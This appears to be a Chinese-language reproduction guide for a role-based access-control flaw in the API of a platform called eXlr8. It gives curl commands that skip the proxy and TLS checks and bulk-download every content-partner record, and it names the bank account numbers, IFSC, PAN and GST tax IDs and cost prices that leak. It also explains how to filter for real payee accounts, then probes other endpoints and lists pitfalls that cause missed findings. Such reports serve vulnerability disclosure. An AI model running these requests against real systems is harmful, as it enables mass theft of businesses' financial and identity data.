# 前置
- 目标：eXlr8 平台上游服务 {stage|prod}-platform-exlr8.<domain>（Go 服务 platformExlr8），Bearer 为 HS256 JWT。
- 需要至少两枚有效 JWT 做矩阵：① SUPER_ADMIN；② PHYSICAL_CP_ADMIN（CP 侧非超管角色）。另备 INTEGRATED_DP_OPERATOR / SUB_DP_ADMIN / DP_ADMIN_WITH_SUB_DP / AUDIT(dpId="*") 四档做负控。
- 全程必须直连绕本机 mitm 代理：`curl -sk --noproxy '*'`（或 python http.client / urllib trust_env=False + 关 SSL 校验）。走代理会改写响应体或 TLS 握手 EOF（curl code=000），是本类目标第一假阴性来源。
- JWT TTL 约 3600s，每轮前重取，并把 claims 的 role/dpId/userID 打印出来存档。

# 0) 基线（必做，否则 401/403 无法定性）
```
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "https://<host>/v1/zz-<rand>"   # 期望 401 | ~103B
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' -H "Authorization: Bearer $T" "https://<host>/v1/content-partners"  # 期望 200
```
零凭据/垃圾 bearer 应 401|~111B；有效但无权限角色应 403|~103B `{"error":"Action not allowed","errCode":"FORBIDDEN","requestId":"..."}`。

# 1) 词形枚举（本条核心）
```
GET /v1/content-partners
GET /v1/content-partners/product-variants
```
命中 200 后进入下一步。
**关键**：历史 44 子路径矩阵只测了 `contentpartner` / `productvariant` / `content-partner` / `contentPartner` 这类单数、无连字符、驼峰形态，全部 404，因此长期被误判为「路由不存在」。必须把「连字符 + 复数」词形纳入字典；并且 `product-variants` 是 `content-partners` 的**子路径**，顶层 `/v1/product-variants` 不存在。

# 2) 全量拉取
```
curl -sk --noproxy '*' -H "Authorization: Bearer $T" "https://<host>/v1/content-partners?limit=1000" -o cp.json
curl -sk --noproxy '*' -H "Authorization: Bearer $T" "https://<host>/v1/content-partners/product-variants?limit=1000" -o pv.json
```
判据：
- cp.json → 200 / ~81KB / `contentPartners` 数组 100 条 / `pagination.hasMore=true`（带 nextCursor，可继续翻页）
- 每条字段：`cpVendorID, cpName, businessName, gstNumber, panNumber, cpType, cpStatus, registeredOfficeAddress, registeredState, registeredPincode, correspondenceAddress/State/Pincode, country, accountName, accountNumber, bankName, branchAddress, ifscCode, businessHeadName/Email/Phone, pocName/Email/Phone, escalationPOCName/Email/Phone, attachments, isDeleted, createdAt, updatedAt`
- 实测 100 条中仅 13 条银行/税号字段非空（其余为空串）：按 `accountNumber != "" or ifscCode != "" or panNumber != ""` 过滤即可直接定位真实收款账户主体，字段形态为 `accountName=<公司名> / accountNumber=12位 / bankName=State Bank of India / ifscCode=SBIN0001234 / gstNumber=27AAEPM1234C1Z9 / panNumber=AAEPM1234C`
- pv.json → 200 / ~60KB / `productVariants` 数组 100 条；字段 `cpProductVariantID, cpID, variantID, productID, costPrice, margin, mrp, pricingType, totalStock, reservedStock, isActive, isDeleted, slug, partnerVariantID, partnerProductID, partnerAmount, partnerSkuName, variantName, productName, currency`
- `costPrice` 是 CP 进货成本价，`mrp` 是挂牌价，二者同响应下发 → 直接还原整条发卡商品的毛利结构；`totalStock/reservedStock` 给出真实可售库存。

# 3) 角色矩阵（证明是「按角色名白名单」而不是「按 dpId 通配」）
同一 host、同一路径，只换 Bearer：
| 主体 | 结果 |
|---|---|
| SUPER_ADMIN | 200 |
| PHYSICAL_CP_ADMIN | 200 |
| INTEGRATED_DP_OPERATOR | 403 / 103B FORBIDDEN |
| SUB_DP_ADMIN | 403 / 103B FORBIDDEN |
| DP_ADMIN_WITH_SUB_DP | 403 / 103B FORBIDDEN |
| AUDIT（dpId="*"，通配租户） | 403 / 103B FORBIDDEN |
| 零凭据 / 垃圾 bearer | 401 / 111B |
判据：只要出现「单个非超管角色 200、其余全部 403」，即为角色名硬编码白名单放行，不是资源归属/租户校验 —— 这类面用「加 dpId 通配」的常规越权思路是打不出来的。

# 4) 爆炸半径定位（区分「读面泄露」与「整平台接管」）
持 PHYSICAL_CP_ADMIN token 对同 host 其他读面打点（实测）：
- `GET /v1/user-roles` → 200 / 26669B（完整 RBAC 角色×功能位图）
- `GET /v1/jobs` → 200 / 61B（空列表）
- `GET /v1/users/b2b`、`GET /v1/products`、`GET /v1/delivery-partners/{dpID}/wallet/{balance,transactions}` → 全 403 / 103B
写面：
- `DELETE /v1/content-partners/product-variants/{uuid}` → 403（CP_ADMIN）
- `DELETE /v1/content-partners/{uuid}` → 404 RECORD_NOT_FOUND（该动词未注册）
- `PATCH /v1/content-partners/product-variants/stocks` → 400 BAD_REQUEST（参数层，未到鉴权）
- `POST /v1/content-partners` → 405 `Allow: PUT`（该资源无 POST）
结论：PHYSICAL_CP_ADMIN 只多拿到 content-partners 读面 + user-roles 读面，无跨 dp 资金面、无写面 → 定为 medium（敏感数据面泄露，非接管链）。同理 `?limit=1000` 一次拖全 100 条，说明分页上限未做角色差异化限制。

# 失败时的常见原因
1) **走 mitm 代理**：响应被改写或 TLS EOF（code=000）→ 全阴性。必须 `--noproxy '*'` / `trust_env=False`。
2) **只测单数/驼峰词形**：`/v1/contentpartner`、`/v1/content-partner`、`/v1/contentPartners` 全部 404，误判「不存在」。必须试 `content-partners` + `product-variants`。
3) **用 AUDIT(dpId="*") 测**：回 403，误以为整条路由被禁。实际是角色名白名单，只有 SUPER_ADMIN / PHYSICAL_CP_ADMIN 两档 200。
4) **limit 未放大**：默认分页只回 10~20 条，误判「数据量小」；必须 `?limit=1000` 并按 `pagination.nextCursor` 翻页。
5) **把 product-variants 当顶级路由**：`/v1/product-variants` → 404。它挂在 `/v1/content-partners/product-variants`。
6) **token 过期（TTL 3600s）**：回 401|111B，与「无权限 403|103B」混淆。每轮前重取并打印 role/dpId claims 佐证。
7) **仅用零凭据探测**：该面零凭据恒 401，必须持有效低/中权角色才能看到洞；纯匿名扫描会漏。